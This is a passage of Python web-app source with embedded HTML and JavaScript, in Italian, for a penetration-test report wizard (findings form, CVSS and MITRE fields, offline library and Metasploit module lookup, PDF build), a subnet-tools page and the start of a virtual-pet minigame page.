  return '<div class="wiz-field" style="border-top:1px solid var(--border);padding-top:12px"><label>'+title+'</label>'+
    '<div style="font-size:12px;color:var(--text2);margin-bottom:6px">'+hint+'</div>'+
    '<div id="'+id+'"></div><button class="btn" onclick="repAdd(\\''+id+'\\')">+ Aggiungi</button></div>';
}}
function repRender(id){{
  var def=REP_DEFS[id]; var el=document.getElementById(id); if(!el)return;
  var rows=def.get();
  el.innerHTML=rows.map(function(r,i){{
    return '<div class="scope-row">'+def.cols.map(function(c){{
      return '<input type="text" value="'+esc(r[c[0]]||'')+'" placeholder="'+esc(c[1])+'" style="flex:'+(c[2]||1)+'" onchange="repSet(\\''+id+'\\','+i+',\\''+c[0]+'\\',this.value)">';
    }}).join('')+'<button class="btn btn-danger" onclick="repDel(\\''+id+'\\','+i+')">×</button></div>';
  }}).join('')||'<p style="color:var(--text2);font-size:12px;margin-bottom:8px">Nessuna voce.</p>';
}}
function repSet(id,i,k,v){{REP_DEFS[id].get()[i][k]=v;schedulePreview();}}
function repDel(id,i){{REP_DEFS[id].get().splice(i,1);repRender(id);schedulePreview();}}
function repAdd(id){{var o={{}};REP_DEFS[id].cols.forEach(function(c){{o[c[0]]='';}});REP_DEFS[id].get().push(o);repRender(id);schedulePreview();}}

// ---- Metodologie ----
var METH_ALL=['OSSTMM','PTES','OWASP','NIST SP 800-115','MITRE ATT&CK'];
function renderMeth(){{
  var el=document.getElementById('w-meth'); if(!el)return;
  var cur=DATA.meta.methodology||[];
  el.innerHTML=METH_ALL.map(function(mname){{
    return '<label style="display:inline-flex;align-items:center;gap:5px;margin-right:14px;font-size:12.5px;color:var(--text)">'+
      '<input type="checkbox" '+(cur.indexOf(mname)>=0?'checked ':'')+'onchange="methToggle(this)" value="'+esc(mname)+'">'+esc(mname)+'</label>';
  }}).join('');
}}
function methToggle(cb){{
  DATA.meta.methodology=DATA.meta.methodology||[];
  var i=DATA.meta.methodology.indexOf(cb.value);
  if(cb.checked&&i<0)DATA.meta.methodology.push(cb.value);
  if(!cb.checked&&i>=0)DATA.meta.methodology.splice(i,1);
  schedulePreview();
}}

// ---- Findings ----
function renderFindings(){{
  var w=document.getElementById('w-findings');
  var fs=DATA.meta.findings;
  if(!fs.length){{w.innerHTML='<p style="color:var(--text2);font-size:12px;margin-bottom:10px">Nessun finding ancora. Aggiungine uno qui sotto.</p>';return;}}
  w.innerHTML=fs.map(function(f,i){{
    return '<div class="finding-item"><span style="color:var(--text2);font-size:12px">SLC-'+String(i+1).padStart(2,'0')+'</span>'+
      sevBadge(f.severity)+'<span class="ft">'+esc(f.title)+'</span>'+
      '<button class="btn" onclick="editFinding('+i+')">Modifica</button>'+
      '<button class="btn btn-danger" onclick="delFinding('+i+')">×</button></div>';
  }}).join('');
}}
function renderFindingForm(){{
  var f = EDIT_IDX>=0 ? DATA.meta.findings[EDIT_IDX] : {{}};
  F_IMAGES = (f.images||[]).map(function(im){{return {{path:im.path,caption:im.caption}};}});
  F_MSFCVES = (f.cves||[]).slice();
  F_MSFMOD = f.msf||'';
  var t = EDIT_IDX>=0 ? 'Modifica finding SLC-'+String(EDIT_IDX+1).padStart(2,'0') : 'Nuovo finding';
  document.getElementById('w-finding-form').innerHTML =
    '<div style="border:1px solid var(--border);border-radius:8px;padding:16px;margin-top:10px;background:var(--surface2)">'+
    '<div style="font-weight:700;margin-bottom:10px;color:var(--accent)">'+t+'</div>'+
    '<div class="wiz-field"><label>Cerca nella libreria finding (offline — XSS, Potato, SMBv1, Kerberoasting…)</label>'+
    '<div style="display:flex;gap:8px"><input type="text" id="f-lib-q" placeholder="es. juicy potato, xss, keepass" style="flex:1;background:var(--bg);color:var(--text);border:1px solid var(--border);border-radius:4px;padding:8px 10px;font-family:inherit;font-size:13px">'+
    '<button class="btn" onclick="libSearch()">Cerca in libreria</button></div></div>'+
    '<div id="f-lib-results"></div>'+
    '<div class="wiz-field"><label>Cerca CVE / modulo in Metasploit (offline — “Usa” compila <strong>tutti</strong> i campi)</label>'+
    '<div style="display:flex;gap:8px"><input type="text" id="f-msf-q" placeholder="es. CVE-2017-0143 oppure eternalblue" style="flex:1;background:var(--bg);color:var(--text);border:1px solid var(--border);border-radius:4px;padding:8px 10px;font-family:inherit;font-size:13px">'+
    '<button class="btn" onclick="msfSearch()">Cerca in MSF</button></div></div>'+
    '<div id="f-msf-results"></div>'+
    field('f-title','Titolo *',f.title,'es. LLMNR/NBT-NS Response Spoofing')+
    '<div class="wiz-grid2">'+
    '<div class="wiz-field"><label>Severità</label>'+sevSelect('f-sev',f.severity||'')+'</div>'+
    field('f-cvss','CVSS 3.1 (vuoto = calcolato dal vettore)',f.cvss,'es. 9.5')+'</div>'+
    field('f-cvss-vector','Vettore CVSS 3.1 (calcola punteggio e severità da solo)',f.cvss_vector,'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H')+
    '<div class="wiz-grid2">'+
    field('f-cwe','CWE (solo numero)',f.cwe,'es. 522')+
    field('f-mitre','MITRE ATT&CK (separati da virgola)',(f.mitre||[]).join(', '),'es. T1190, T1059')+'</div>'+
    '<div class="wiz-grid2">'+
    '<div class="wiz-field"><label>Stato</label>'+statusSelect('f-status',f.status||'open')+'</div>'+
    field('f-assets','Asset interessati',f.assets,DATA.meta.domain)+'</div>'+
    '<div class="wiz-field"><label>CVE associate</label><div id="f-cves" style="font-size:12px;color:var(--accent);font-family:monospace;min-height:16px">'+esc(F_MSFCVES.join(', '))+'</div></div>'+
    textarea('f-desc','Descrizione (incl. causa)',f.description,70)+
    textarea('f-impact','Impatto',f.impact,60)+
    textarea('f-remediation','Remediation',f.remediation,60)+
    field('f-refs','Riferimenti (URL)',f.refs,'https://nvd.nist.gov/vuln/detail/CVE-...')+
    textarea('f-evidence','Evidenze testuali (output comandi — di default racchiuse in ```, toglile pure se non servono)',(EDIT_IDX>=0?(f.evidence||''):(f.evidence&&f.evidence.trim()?f.evidence:'```\\n\\n```')),70)+
    '<div class="wiz-field"><label>Immagini evidenza (con didascalia sotto)</label>'+
    '<div id="f-images"></div>'+
    '<div style="display:flex;gap:8px;align-items:center;margin-top:6px">'+
    '<input type="file" id="f-img-file" accept="image/*" style="font-size:12px;color:var(--text2)">'+
    '<input type="text" id="f-img-cap" placeholder="Didascalia (contesto sotto l’immagine)" style="flex:1;background:var(--bg);color:var(--text);border:1px solid var(--border);border-radius:4px;padding:7px 10px;font-family:inherit;font-size:12px">'+
    '<button class="btn" onclick="uploadFindingImage()">+ Immagine</button></div></div>'+
    '<button class="btn btn-primary" onclick="saveFinding()">'+(EDIT_IDX>=0?'Salva modifica':'+ Aggiungi finding')+'</button> '+
    (EDIT_IDX>=0?'<button class="btn" onclick="EDIT_IDX=-1;renderFindingForm()">Annulla</button>':'')+
    '</div>';
  renderFImages();
}}

// ---- Ricerca libreria finding (offline) ----
var LIB_RESULTS = [];
function libSearch(){{
  var q=gv('f-lib-q');
  if(!q){{alert('Scrivi qualcosa da cercare (es. xss, potato, smbv1).');return;}}
  var box=document.getElementById('f-lib-results');
  box.innerHTML='<p style="font-size:12px;color:var(--text2)">Ricerca nella libreria…</p>';
  fetch('/api/report/lib-search?q='+encodeURIComponent(q))
  .then(r=>r.json()).then(d=>{{
    if(!d.ok){{box.innerHTML='<p style="font-size:12px;color:var(--red)">'+esc(d.error||'Ricerca non disponibile')+'</p>';return;}}
    LIB_RESULTS=d.results||[];
    if(!LIB_RESULTS.length){{box.innerHTML='<p style="font-size:12px;color:var(--text2)">Nessuna voce trovata in libreria.</p>';return;}}
    box.innerHTML='<div style="font-size:11px;color:var(--text2);margin-bottom:6px">'+LIB_RESULTS.length+' voci in libreria — clicca “Usa” per compilare il finding:</div>'+
      LIB_RESULTS.map(function(r,i){{
        return '<div class="msf-result"><span class="msf-name">'+esc(r.title)+'</span> '+(r.severity?sevBadge(r.severity):'')+
          (r.category?' <span class="msf-cve">'+esc(r.category)+'</span>':'')+
          (r.cvss?' <span class="msf-cve">CVSS '+esc(r.cvss)+'</span>':'')+
          ' <button class="btn" style="float:right;padding:2px 10px;font-size:11px" onclick="libUse('+i+')">Usa</button>'+
          '<div class="msf-desc">'+esc((r.description||'').slice(0,180))+'</div></div>';
      }}).join('');
  }}).catch(()=>{{box.innerHTML='<p style="font-size:12px;color:var(--red)">Errore di rete</p>';}});
}}
function libUse(i){{
  var r=LIB_RESULTS[i]; if(!r)return;
  document.getElementById('f-title').value=r.title;
  if(r.severity)document.getElementById('f-sev').value=r.severity;
  if(r.cwe)document.getElementById('f-cwe').value=r.cwe;
  if(r.cvss)document.getElementById('f-cvss').value=r.cvss;
  if(r.cvss_vector)document.getElementById('f-cvss-vector').value=r.cvss_vector;
  if(r.mitre&&r.mitre.length)document.getElementById('f-mitre').value=r.mitre.join(', ');
  document.getElementById('f-desc').value=r.description||'';
  document.getElementById('f-impact').value=r.impact||'';
  document.getElementById('f-remediation').value=r.remediation||'';
  if(r.refs)document.getElementById('f-refs').value=r.refs;
  if(r.verification && !document.getElementById('f-evidence').value.replace(/`/g,'').trim())
    document.getElementById('f-evidence').value='```\\n'+String(r.verification).trim()+'\\n```';
  if(!gv('f-assets')){{
    var hosts=(DATA.meta.scope||[]).map(function(x){{return (x.host||'').trim();}}).filter(function(x){{return x;}});
    document.getElementById('f-assets').value=hosts.join(', ')||DATA.meta.domain||'';
  }}
  document.getElementById('f-lib-results').innerHTML='<p style="font-size:12px;color:var(--green)">✔ Campi compilati da libreria ('+esc(r.id)+') — adattali al caso specifico.</p>';
}}

// ---- Ricerca Metasploit (offline) ----
var MSF_RESULTS = [];
var F_MSFCVES = [];
var F_MSFMOD = '';
function msfSearch(){{
  var q=gv('f-msf-q');
  if(!q){{alert('Scrivi una CVE o un nome modulo da cercare.');return;}}
  var box=document.getElementById('f-msf-results');
  box.innerHTML='<p style="font-size:12px;color:var(--text2)">Ricerca nel db locale di Metasploit… (può richiedere alcuni secondi)</p>';
  fetch('/api/report/msf-search?q='+encodeURIComponent(q))
  .then(r=>r.json()).then(d=>{{
    if(!d.ok){{box.innerHTML='<p style="font-size:12px;color:var(--red)">'+esc(d.error||'Ricerca non disponibile')+'</p>';return;}}
    MSF_RESULTS=d.results||[];
    if(!MSF_RESULTS.length){{box.innerHTML='<p style="font-size:12px;color:var(--text2)">Nessun modulo trovato per questa ricerca.</p>';return;}}
    box.innerHTML='<div style="font-size:11px;color:var(--text2);margin-bottom:6px">'+MSF_RESULTS.length+' moduli (fonte: '+esc(d.source)+') — clicca “Usa” per compilare il finding:</div>'+
      MSF_RESULTS.map(function(r,i){{
        return '<div class="msf-result"><span class="msf-name">'+esc(r.fullname)+'</span> '+sevBadge(r.severity)+
          (r.cves&&r.cves.length?' <span class="msf-cve">'+esc(r.cves.join(', '))+'</span>':'')+
          ' <button class="btn" style="float:right;padding:2px 10px;font-size:11px" onclick="msfUse('+i+')">Usa</button>'+
          '<div class="msf-desc">'+esc((r.description||'').slice(0,180))+'</div></div>';
      }}).join('');
  }}).catch(()=>{{box.innerHTML='<p style="font-size:12px;color:var(--red)">Errore di rete</p>';}});
}}
function msfUse(i){{
  var r=MSF_RESULTS[i]; if(!r)return;
  document.getElementById('f-title').value=r.name.replace(/_/g,' ');
  document.getElementById('f-sev').value=r.severity;
  document.getElementById('f-desc').value=r.description||('Modulo Metasploit: '+r.fullname);
  F_MSFCVES=(r.cves||[]).slice();
  F_MSFMOD=r.fullname||'';
  document.getElementById('f-cves').textContent=F_MSFCVES.join(', ');
  // compila TUTTE le caselle con i dati offline del modulo MSF
  if(r.cwe)document.getElementById('f-cwe').value=r.cwe;
  if(r.cvss)document.getElementById('f-cvss').value=r.cvss+' (stima)';
  if(r.impact)document.getElementById('f-impact').value=r.impact;
  if(r.remediation)document.getElementById('f-remediation').value=r.remediation;
  if(!gv('f-assets')){{
    var hosts=(DATA.meta.scope||[]).map(function(x){{return (x.host||'').trim();}}).filter(function(x){{return x;}});
    document.getElementById('f-assets').value=hosts.join(', ')||DATA.meta.domain||'';
  }}
  document.getElementById('f-refs').value=r.refs_fmt||(F_MSFCVES.length?
    F_MSFCVES.map(function(c){{return 'https://nvd.nist.gov/vuln/detail/'+c;}}).join(' '):
    'https://www.rapid7.com/db/modules/'+r.fullname);
  document.getElementById('f-msf-results').innerHTML='<p style="font-size:12px;color:var(--green)">✔ Tutti i campi compilati da '+esc(r.fullname)+' — controllali e adattali al caso specifico.</p>';
}}

// ---- Immagini evidenza ----
function renderFImages(){{
  var w=document.getElementById('f-images');
  if(!w)return;
  w.innerHTML=F_IMAGES.map(function(im,i){{
    return '<div class="fimg-row"><span class="fimg-path">'+esc(im.path)+'</span>'+
      '<span style="color:var(--text2)">'+esc(im.caption||'(nessuna didascalia)')+'</span>'+
      '<button class="btn btn-danger" style="padding:2px 8px;font-size:11px" onclick="F_IMAGES.splice('+i+',1);renderFImages()">×</button></div>';
  }}).join('')||'<p style="font-size:11px;color:var(--text2);margin:2px 0">Nessuna immagine allegata.</p>';
}}
function uploadFindingImage(){{
  var fi=document.getElementById('f-img-file');
  if(!fi.files||!fi.files.length){{alert('Scegli un file immagine.');return;}}
  uploadAssetFile(fi.files[0],'evidence',function(path){{
    F_IMAGES.push({{path:path,caption:gv('f-img-cap')}});
    document.getElementById('f-img-cap').value=''; fi.value='';
    renderFImages();
  }});
}}

// ---- Upload asset (immagini evidenza, logo, firma) ----
function uploadAssetFile(file,kind,cb){{
  var reader=new FileReader();
  reader.onload=function(){{
    var b64=reader.result.split(',')[1];
    fetch('/api/report/asset',{{method:'POST',headers:{{'Content-Type':'application/json'}},
      body:JSON.stringify({{slug:SLUG,kind:kind,filename:file.name,data:b64}})
    }}).then(r=>r.json()).then(d=>{{
      if(d.ok)cb(d.path); else alert(d.error||'Upload fallito');
    }}).catch(()=>alert('Errore di rete durante l’upload'));
  }};
  reader.readAsDataURL(file);
}}
function uploadAsset(input,kind){{
  if(!input.files||!input.files.length)return;
  uploadAssetFile(input.files[0],kind,function(path){{
    DATA.meta.style=DATA.meta.style||{{}};
    if(kind==='logo'){{DATA.meta.style.logo=path;document.getElementById('w-logo-cur').textContent='Attuale: '+path;}}
    else {{DATA.meta.style.signature=path;document.getElementById('w-sig-cur').textContent='Attuale: '+path;}}
  }});
}}

// ---- Stile ----
function stylePresetSelect(val){{
  return '<select id="w-preset">'+Object.keys(STYLE_PRESETS).map(function(k){{
    return '<option value="'+k+'"'+(k===val?' selected':'')+'>'+STYLE_PRESETS[k]+'</option>';
  }}).join('')+'</select>';
}}
function editFinding(i){{EDIT_IDX=i;renderFindingForm();window.scrollTo({{top:document.getElementById('w-finding-form').offsetTop-60,behavior:'smooth'}});}}
function saveFinding(){{
  var title=gv('f-title');
  if(!title){{alert('Inserisci il titolo del finding.');return;}}
  var mitreRaw=gv('f-mitre');
  var f={{title:title,severity:gv('f-sev'),cvss:gv('f-cvss'),cvss_vector:gv('f-cvss-vector'),
         cwe:gv('f-cwe'),status:gv('f-status'),
         mitre:mitreRaw?mitreRaw.split(',').map(function(t){{return t.trim().toUpperCase();}}).filter(function(t){{return t;}}):[],
         cves:F_MSFCVES.slice(),msf:F_MSFMOD,
         assets:gv('f-assets'),description:document.getElementById('f-desc').value,
         impact:document.getElementById('f-impact').value,
         remediation:document.getElementById('f-remediation').value,
         refs:gv('f-refs'),evidence:document.getElementById('f-evidence').value,
         images:F_IMAGES.slice()}};
  fetch('/api/report/finding',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{slug:SLUG,index:EDIT_IDX>=0?EDIT_IDX:null,finding:f}})
  }}).then(r=>r.json()).then(d=>{{
    if(d.ok){{EDIT_IDX=-1;loadData();}}
    else alert(d.error||'Errore');
  }}).catch(()=>alert('Errore di rete'));
}}
function delFinding(i){{
  if(!confirm('Eliminare il finding SLC-'+String(i+1).padStart(2,'0')+'?'))return;
  fetch('/api/report/finding/delete',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{slug:SLUG,index:i}})
  }}).then(r=>r.json()).then(d=>{{if(d.ok)loadData();else alert(d.error||'Errore');}})
  .catch(()=>alert('Errore di rete'));
}}

// ---- Sommario finale ----
function renderSummary(){{
  var fs=DATA.meta.findings;
  var c={{critical:0,high:0,medium:0,low:0,info:0}};
  fs.forEach(function(f){{if(c[f.severity]!==undefined)c[f.severity]++;}});
  document.getElementById('w-summary').innerHTML=
    '<div style="border:1px solid var(--border);border-radius:8px;padding:14px;margin-top:8px;background:var(--bg)">'+
    '<div style="font-size:12px;color:var(--text2);margin-bottom:8px">Riepilogo automatico — '+fs.length+' finding totali:</div>'+
    '<div style="display:flex;gap:8px;flex-wrap:wrap;align-items:center">'+
    sevBadge('critical')+' '+c.critical+' &nbsp; '+sevBadge('high')+' '+c.high+' &nbsp; '+
    sevBadge('medium')+' '+c.medium+' &nbsp; '+sevBadge('low')+' '+c.low+' &nbsp; '+
    sevBadge('info')+' '+c.info+'</div>'+
    '<div style="margin-top:14px;display:flex;gap:8px;flex-wrap:wrap">'+
    '<a class="btn" href="/report/view/'+SLUG+'" target="_blank">Anteprima completa</a>'+
    (DATA.pdf?'<a class="btn" href="/report/pdf/'+SLUG+'" target="_blank">Apri PDF</a>':'')+
    '<button class="btn btn-primary" onclick="buildPdf(this)">Genera PDF</button></div>'+
    '<div style="font-size:12px;color:var(--text2);margin-top:10px">Da console: <code>report edit '+SLUG+'</code> (VS Code) · <code>report build '+SLUG+'</code> (PDF)</div>'+
    '</div>';
}}
function buildPdf(btn){{
  btn.disabled=true;btn.textContent='Build…';
  saveStep(false,function(){{
    fetch('/api/report/build',{{method:'POST',headers:{{'Content-Type':'application/json'}},
      body:JSON.stringify({{slug:SLUG}})
    }}).then(r=>r.json()).then(d=>{{
      btn.disabled=false;btn.textContent='Genera PDF';
      if(d.ok){{alert('PDF generato!');loadData();}}else alert('Build fallito:\\n'+(d.error||'errore'));
    }}).catch(()=>{{btn.disabled=false;btn.textContent='Genera PDF';alert('Errore di rete');}});
  }});
}}

// ---- Salvataggio step ----
function saveStep(advance,cb){{
  var s=STEPS[CUR].id;
  var done=function(ok,msg){{
    if(cb){{cb();return;}}
    if(ok&&advance&&CUR<STEPS.length-1)go(CUR+1);
    else if(ok)loadData(true);
    else if(msg)alert(msg);
  }};
  if(s==='info'){{
    var client=gv('w-client');
    if(!client){{alert('Il nome del cliente è obbligatorio.');return;}}
    DATA.meta.client=client;DATA.meta.rtype=gv('w-rtype');DATA.meta.domain=gv('w-domain');
    postMeta(done);
  }} else if(s==='contatti'){{
    postMeta(done); // i repeaters aggiornano già DATA.meta
  }} else if(s==='approccio'){{
    DATA.meta.box=gv('w-box');DATA.meta.date_start=gv('w-dstart');DATA.meta.date_end=gv('w-dend');
    DATA.meta.time_start=gv('w-tstart');DATA.meta.time_end=gv('w-tend');
    DATA.meta.risk_override=gv('w-risk');
    postMeta(done);
  }} else if(s==='perimetro'){{
    DATA.meta.scope=DATA.meta.scope.filter(function(r){{return r.host.trim()||r.desc.trim();}});
    postMeta(done);
  }} else if(s==='findings'){{
    done(true); // i finding si salvano singolarmente
  }} else if(s==='walkthrough'){{
    saveSection('compromissione',document.getElementById('w-compromissione').value,function(){{
      saveSection('walkthrough',document.getElementById('w-walkthrough').value,function(){{done(true);}});
    }});
  }} else if(s==='remediation'){{
    saveSection('remediation_breve',document.getElementById('w-rem-breve').value,function(){{
      saveSection('remediation_medio',document.getElementById('w-rem-medio').value,function(){{
        saveSection('remediation_lungo',document.getElementById('w-rem-lungo').value,function(){{done(true);}});
      }});
    }});
  }} else if(s==='compromessi'){{
    saveSection('appendice_note',document.getElementById('w-app-note').value,function(){{
      postMeta(done); // host/utenti/credenziali/bonifica sono in DATA.meta
    }});
  }} else if(s==='stile'){{
    DATA.meta.style=DATA.meta.style||{{}};
    DATA.meta.style.preset=gv('w-preset');
    DATA.meta.style.color='';
    DATA.meta.style.color2='';
    DATA.meta.style.author=gv('w-author');
    DATA.meta.style.company=gv('w-company');
    DATA.meta.style.role=gv('w-role');
    postMeta(done);
  }} else if(s==='markdown'){{
    fetch('/api/report/raw',{{method:'POST',headers:{{'Content-Type':'application/json'}},
      body:JSON.stringify({{slug:SLUG,content:document.getElementById('w-md').value}})
    }}).then(r=>r.json()).then(d=>done(d.ok,d.error)).catch(()=>done(false,'Errore di rete'));
  }} else if(s==='finale'){{
    saveSection('considerazioni',document.getElementById('w-considerazioni').value,function(){{done(true);}});
  }}
}}
function postMeta(done){{
  fetch('/api/report/meta',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{slug:SLUG,meta:DATA.meta}})
  }}).then(r=>r.json()).then(d=>done(d.ok,d.error)).catch(()=>done(false,'Errore di rete'));
}}
function saveSection(name,content,done){{
  fetch('/api/report/section',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{slug:SLUG,section:name,content:content}})
  }}).then(r=>r.json()).then(d=>done(d.ok,d.error)).catch(()=>done(false,'Errore di rete'));
}}

function loadData(stay){{
  fetch('/api/report/data?slug='+encodeURIComponent(SLUG))
  .then(r=>r.json()).then(d=>{{
    if(!d.ok){{document.getElementById('wiz-panel').innerHTML='<p style="color:var(--red)">'+esc(d.error)+'</p>';return;}}
    DATA=d;
    if(!stay)renderNav(),renderStep();
    else refreshPreview();
  }});
}}
loadData();
</script>"""
    return _base_html(f"Wizard — {client_e}", body, active="report")


def _subnettools_raw() -> str:
    f = PROJECT_ROOT / "assets" / "subnettools.html"
    return f.read_text(encoding="utf-8", errors="replace")


def _page_subnettools() -> str:
    body = """<div style="padding:0;height:calc(100vh - 49px);display:flex;flex-direction:column">
<iframe src="/subnettools/raw" title="SubnetTools"
  style="flex:1;width:100%;border:0;background:#fff"></iframe>
</div>"""
    return _base_html("SubnetTools", body, active="subnettools")


def _page_pet() -> str:
    import json as _json
    from lib.pet import (
        _FISH, _PET_HAPPY_LINES, _PET_ANNOY_LINES,
        _PET_SAD_LINE, _8BALL_ANSWERS, _WORDLE_WORDS,
    )
    fish_js = _json.dumps(_FISH, ensure_ascii=False)
    happy_js = _json.dumps(_PET_HAPPY_LINES, ensure_ascii=False)
    annoy_js = _json.dumps(_PET_ANNOY_LINES, ensure_ascii=False)
    sad_js = _json.dumps(_PET_SAD_LINE, ensure_ascii=False)
    ball_js = _json.dumps(_8BALL_ANSWERS, ensure_ascii=False)
    wordle_js = _json.dumps(_WORDLE_WORDS, ensure_ascii=False)

    seal_art = html.escape(_load_seal_art())
    wag_frames = _load_wag_frames()
    wag_frames_js = _json.dumps(wag_frames, ensure_ascii=False)
    bark_frames = _load_bark_frames()
    bark1_js = _json.dumps(bark_frames[0], ensure_ascii=False)
    bark2_js = _json.dumps(bark_frames[1], ensure_ascii=False)
    tips = _load_tips()
    tip = random.choice(tips) if tips else "SeaLion"
    ver = _sl_version_hash()
    body = f"""\
<style>
.pet-float-msg{{position:absolute;pointer-events:none;font-weight:700;font-size:15px;white-space:nowrap;z-index:10;animation:petFloatUp 1.8s ease-out forwards}}
@keyframes petFloatUp{{0%{{opacity:1;transform:translateY(0)}}100%{{opacity:0;transform:translateY(-50px)}}}}
.pet-fish-swim{{position:absolute;white-space:pre;font-family:'Courier New',monospace;font-size:10px;color:var(--green,#2ecc71);pointer-events:none;z-index:5;animation:petFishSwim 2.2s linear forwards}}
@keyframes petFishSwim{{0%{{right:-130px;opacity:0}}8%{{opacity:1}}75%{{opacity:1}}100%{{right:60%;opacity:0}}}}
.pet-action-btn{{display:block;width:100%;text-align:left;background:none;border:1px solid var(--border);color:var(--text);padding:7px 12px;border-radius:4px;cursor:pointer;font-size:13px;font-family:inherit;transition:border-color .15s,color .15s}}
.pet-action-btn:hover{{border-color:var(--accent);color:var(--accent)}}
.pet-stat-bar{{display:flex;align-items:center;gap:8px;font-size:12px;color:var(--text2)}}
.pet-stat-bar .bar{{flex:1;height:6px;background:var(--border);border-radius:3px;overflow:hidden}}
.pet-stat-bar .fill{{height:100%;border-radius:3px;transition:width .4s,background .4s}}
.pet-stat-bar .pct{{width:30px;text-align:right}}
.pet-sidebar-name{{color:var(--accent);cursor:pointer;font-weight:600}}
.pet-sidebar-name:hover{{text-decoration:underline}}
.pet-name-input{{background:var(--bg);border:1px solid var(--accent);border-radius:4px;padding:2px 6px;color:var(--accent);font-size:13px;font-family:inherit;outline:none;width:100%}}
.seal-scene{{position:relative}}
.shake-anim{{animation:shakeIt .5s ease-in-out}}
@keyframes shakeIt{{0%,100%{{transform:translateX(0)}}20%{{transform:translateX(-6px)}}40%{{transform:translateX(6px)}}60%{{transform:translateX(-4px)}}80%{{transform:translateX(4px)}}}}
.bj-cards{{display:flex;gap:6px;flex-wrap:wrap;margin:8px 0}}
.bj-card{{width:50px;height:70px;background:var(--bg);border:2px solid var(--border);border-radius:6px;display:flex;align-items:center;justify-content:center;font-size:18px;font-weight:700;color:var(--text);position:relative}}
.bj-card.red{{color:var(--red,#e74c3c)}}
.bj-card.hidden{{background:var(--surface);color:var(--border)}}
.wordle-grid{{display:flex;flex-direction:column;gap:3px;margin:8px 0}}
.wordle-row{{display:flex;gap:3px}}
.wordle-cell{{width:40px;height:40px;border:2px solid var(--border);border-radius:4px;display:flex;align-items:center;justify-content:center;font-size:18px;font-weight:700;text-transform:uppercase;color:var(--text)}}
.wordle-cell.correct{{background:var(--green,#2ecc71);border-color:var(--green,#2ecc71);color:#fff}}
.wordle-cell.present{{background:var(--yellow,#f39c12);border-color:var(--yellow,#f39c12);color:#fff}}
.wordle-cell.absent{{background:var(--text2);border-color:var(--text2);color:#fff;opacity:.6}}
.wordle-cell.filled{{border-color:var(--text2)}}
.wordle-kb{{display:flex;flex-direction:column;gap:3px;margin:8px 0}}
.wordle-kb-row{{display:flex;gap:3px}}
.wordle-key{{min-width:28px;height:34px;border:1px solid var(--border);border-radius:4px;background:var(--surface);color:var(--text);font-size:12px;font-weight:600;cursor:pointer;display:flex;align-items:center;justify-content:center;padding:0 6px;text-transform:uppercase;font-family:inherit}}
.wordle-key:hover{{background:var(--bg);border-color:var(--text2)}}
.wordle-key.correct{{background:var(--green,#2ecc71);border-color:var(--green,#2ecc71);color:#fff}}
.wordle-key.present{{background:var(--yellow,#f39c12);border-color:var(--yellow,#f39c12);color:#fff}}
.wordle-key.absent{{background:var(--text2);border-color:var(--text2);color:#fff;opacity:.5}}
.wordle-key.wide{{min-width:46px;font-size:10px}}
.ball-circle{{width:100px;height:100px;border-radius:50%;background:linear-gradient(135deg,#1a1a2e,#16213e);border:3px solid var(--accent);display:flex;align-items:center;justify-content:center;margin:12px auto}}
.ball-circle.shaking{{animation:ballShake .6s ease-in-out}}
@keyframes ballShake{{0%,100%{{transform:rotate(0)}}20%{{transform:rotate(-8deg)}}40%{{transform:rotate(8deg)}}60%{{transform:rotate(-5deg)}}80%{{transform:rotate(5deg)}}}}
.ball-inner{{width:40px;height:40px;border-radius:50%;background:var(--accent);display:flex;align-items:center;justify-content:center;font-size:18px;font-weight:700;color:#fff}}
@keyframes barrelRoll{{0%{{transform:rotate(0)}}100%{{transform:rotate(360deg)}}}}
</style>

<div class="home-layout">
<div class="sidebar">
  <div class="info-box">
    <div class="label">Versione:</div>
    <div class="value">v{ver}</div>
  </div>
  <div class="info-box">
    <div class="label">Statistiche Sealion</div>
    <div style="margin-top:6px">
      <div class="pet-sidebar-name" id="pet-name-display"></div>
      <div style="margin-top:8px;display:flex;flex-direction:column;gap:6px">
        <div class="pet-stat-bar"><span style="width:55px;flex-shrink:0">Felicità</span><div class="bar"><div class="fill" id="bar-happy"></div></div><span class="pct" id="val-happy"></span></div>
        <div class="pet-stat-bar"><span style="width:55px;flex-shrink:0">Sazietà</span><div class="bar"><div class="fill" id="bar-full"></div></div><span class="pct" id="val-full"></span></div>
      </div>
      <div id="pet-mood" style="font-size:12px;color:var(--text2);margin-top:6px"></div>
    </div>
  </div>
  <div class="info-box">
    <div class="label">Azioni:</div>
    <div style="display:flex;flex-direction:column;gap:4px;margin-top:6px">
      <button class="pet-action-btn" data-cmd="feed">Feed</button>
      <button class="pet-action-btn" data-cmd="games">Games</button>
      <button class="pet-action-btn" data-cmd="minigame">Pentest Minigame</button>
      <button class="pet-action-btn" data-cmd="annoy">Annoy</button>
    </div>
  </div>
  <div class="info-box">
    <div class="label">SeaLion Pet:</div>
    <a href="/" style="color:var(--accent);font-size:13px">Torna alla console</a>
  </div>
</div>
<div class="main-area">
  <div class="seal-container">
    <div class="seal-scene" id="seal-scene">
      <pre class="seal-art" id="pet-art">{seal_art}</pre>
      <div class="seal-bubble-wrap">
        <div class="seal-bubble" id="pet-bubble">{html.escape(tip)}</div>
      </div>
    </div>
  </div>
  <div class="terminal-input">
    <div id="term-output"></div>
    <div class="suggestions" id="suggestions"></div>
    <div class="prompt-line">
      <span class="user">user@slweb</span>:<span class="path">~</span>$&nbsp;
      <input type="text" id="term-input" placeholder="feed, play, games, minigame, help..." autocomplete="off" spellcheck="false">
    </div>
  </div>
</div>
</div>

<script>
(function(){{
const FISH={fish_js};
const HAPPY_LINES={happy_js};
const ANNOY_LINES={annoy_js};
const SAD_LINE={sad_js};
const BALL_ANSWERS={ball_js};
const WORDLE_WORDS={wordle_js};

function loadPet(){{
  var raw=localStorage.getItem('sl_pet');
  var pet=raw?JSON.parse(raw):{{name:'SeaLion',happiness:50,fullness:50,last_fed:'',updated:0}};
  var u=parseFloat(pet.updated)||0;
  var el=u>0?Math.max(0,Date.now()/1000-u):0;
  var tk=Math.floor(el/600);
  if(tk>0){{pet.happiness=Math.max(0,(pet.happiness||50)-tk);pet.fullness=Math.max(0,(pet.fullness||50)-tk);}}
  pet.happiness=Math.min(100,Math.max(0,pet.happiness||0));
